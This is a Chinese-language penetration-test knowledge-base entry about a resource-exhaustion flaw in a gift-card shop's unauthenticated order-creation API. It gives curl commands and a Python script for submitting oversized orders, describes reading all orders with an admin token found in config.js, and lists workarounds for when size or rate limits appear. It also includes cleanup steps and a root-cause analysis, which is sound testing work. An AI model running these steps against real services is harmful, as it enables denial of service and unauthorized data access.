# 礼品卡电商 /api/orders.php：create 零鉴权 + 无任何请求体/条数上限 → 订单文件存储与读侧带宽耗尽

> 同一端点上的**另一条**独立缺陷（价格/状态/凭证由客户端决定）见 kb `giftcard-orders-create-client-trusted-total-status-code-addr`。
> 本条只讲「无鉴权 + 无大小/条数上限 → 落盘放大 + 读侧全量放大」的资源耗尽面，两条不要混为一谈。

## 一、前置条件
- **无**。`create` 动作不需要 token / Cookie / Referer。
- 一个能发大请求体的 HTTP 客户端（`curl --data-binary @file` 或 python 生成 json）。
- 直连：`curl --noproxy '*'`（走代理易被改写状态码，是常见假阴性）。
- 先看前端 bundle 确认真实端点为 `POST /api/orders.php`（`/assets/js/store.js`、`config.js`）。

## 二、判定链（四步，缺一步都不能定性）

### Step 0 匿名基线
```http
POST /api/orders.php HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"action":"create","order":{"id":"GV-BASE-<ts>","createdAt":"<iso>","status":"pending","email":"pt@example.com","items":[{"id":"psn","denom":10,"qty":1,"price":10,"lineTotal":10}],"subtotal":10,"total":10,"coin":"BTC","cryptoAmount":"0.001"}}
```
→ `201 {"ok":true,"order":{...}}`（无任何 token）

### Step 1 大请求体被原样接受（无 nginx 413、无 PHP 内存/长度报错）
```bash
python3 - <<'PY'
import json
blob = "A" * (16*1024*1024)          # 16MB
body = {"action":"create","order":{"id":"GV-SZ16-<ts>","createdAt":"2026-01-01T00:00:00.000Z",
        "status":"pending","email":"pt@example.com",
        "items":[{"id":"psn","denom":10,"qty":1,"price":10,"lineTotal":10}],
        "subtotal":10,"total":10,"coin":"BTC","cryptoAmount":"0.001","blob":blob}}
open("sz16.json","w").write(json.dumps(body))
PY
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data-binary @sz16.json "https://<HOST>/api/orders.php" \
  -o szr16.json -w 'CODE=%{http_code} LEN=%{size_download}\n'
# → CODE=201 LEN=16777513（与提交体同量级，超大字段被原样回显并落库）
```
2MB / 8MB 同理：`CODE=201 LEN=2097448` / `LEN=8388904`。

### Step 2 无条数/速率上限 → 存储线性膨胀
把 `id` 换成 `GV-SZ16b-<ts>` 重复提交数百~上千次：每次均 201，无 429 / 无配额提示，`orders.json` 随体积线性增长。
字段长度同样无限制：`id` 传 300 字符、5000 字符均 201 落库（list 中可见 max id len≈5003）。

### Step 3 读侧无分页 → 写入放大直接转成读放大
```http
GET /api/orders.php?token=<config.js 里的 adminToken> HTTP/1.1
Host: <HOST>
```
→ `200`，`LEN` 等于全部订单全文长度（实测 68 条时已达 **1078646** 字节）。
追加 `&limit=1` / `&page=1&limit=100` / `&offset=0` / `&all=1` / `&count=1` / `&fields=all` 后**长度完全不变** ⇒ 无分页、每次全量读整个文件。

### Step 4 确认是真落盘（不是只回显）
```http
POST /api/orders.php
{"action":"delete","token":"<adminToken>","id":"GV-SZ16-<ts>"}
```
→ `200 {"ok":true}`（能被按 id 精确删除 ⇒ 之前确实写进了订单存储）。

## 三、判据
1. `create` 无 token 返回 201，且超大字节能被完整接收（无 413 / 无 500 内存错误）。
2. 重复提交无常量速率限制（无 429、无配额提示）。
3. `list` 响应长度随订单数线性增长，且任何分页参数都不生效 ⇒ 读侧全量读文件。
4. 能按 id 删除 ⇒ 写入真实持久化。

## 四、危害与根因
- 存储层背景：`/api/orders.json` 被 nginx 精确单文件 deny（403），`/api/xyz.json` 等均 404 ⇒ 订单持久化就是这个**明文 JSON 单文件**，服务端无数据库。因此无限写入直接落在同一文件上，且每次 list 都要全量读取 ⇒ 存储与带宽/内存双重放大，最终可令全站订单查询不可用。
- 根因三条：`create` 无鉴权、无 body 大小/字段长度/条数限制、`list` 无分页。

## 五、测试卫生（务必照做）
- 只用探针标识（如 `email=pt@example.com` + 可识别 id 前缀）。
- 结束后按 id 逐条 `delete` 清理；本轮 28 条探针订单已全部精确删除，残留 0，未触碰真实订单。

## 六、失败时的常见原因
1. `413 Request Entity Too Large` → nginx `client_max_body_size` 已收紧，改试 8MB/2MB 找阈值，或换更大字段长度维度的放大（此路线降级为「有限放大」）。
2. `429` / 出现配额提示 → 已加限流，只能做低频验证，不宜再放大。
3. `list` 支持 `limit` 且响应长度随之变化 → 读侧放大不成立，仅剩写侧存储面。
4. 201 但回读/删除失败 → 可能是纯回显未落库（内存态），危害降级。
5. 全流程超时/状态码异常 → 本机代理干扰，改 `--noproxy '*'`。